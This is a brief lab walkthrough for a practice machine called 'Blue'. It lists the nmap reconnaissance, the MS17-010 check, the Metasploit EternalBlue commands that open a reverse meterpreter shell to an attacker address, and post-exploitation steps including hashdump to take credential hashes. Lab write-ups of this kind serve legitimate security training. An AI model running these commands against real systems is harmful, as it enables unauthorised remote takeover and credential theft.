# Blue — Walkthrough

**Difficulty:** Easy | **Category:** Windows Exploitation (EternalBlue)

## Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
```
Ports 135, 139, 445 (SMB) open; OS fingerprint indicates Windows 7.

## Vulnerability Confirmation
```bash
nmap --script smb-vuln-ms17-010 -p 445 <TARGET_IP>
```
Confirms `VULNERABLE` for MS17-010.

## Exploitation
```
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <TARGET_IP>
set LHOST <ATTACKER_IP>
set payload windows/x64/meterpreter/reverse_tcp
run
```
Drops directly into a `meterpreter` session as `NT AUTHORITY\SYSTEM` — no further privesc needed.

## Post-Exploitation
```
getuid
hashdump
search -f flag*.txt
```
Locates the challenge flags under user profile directories.
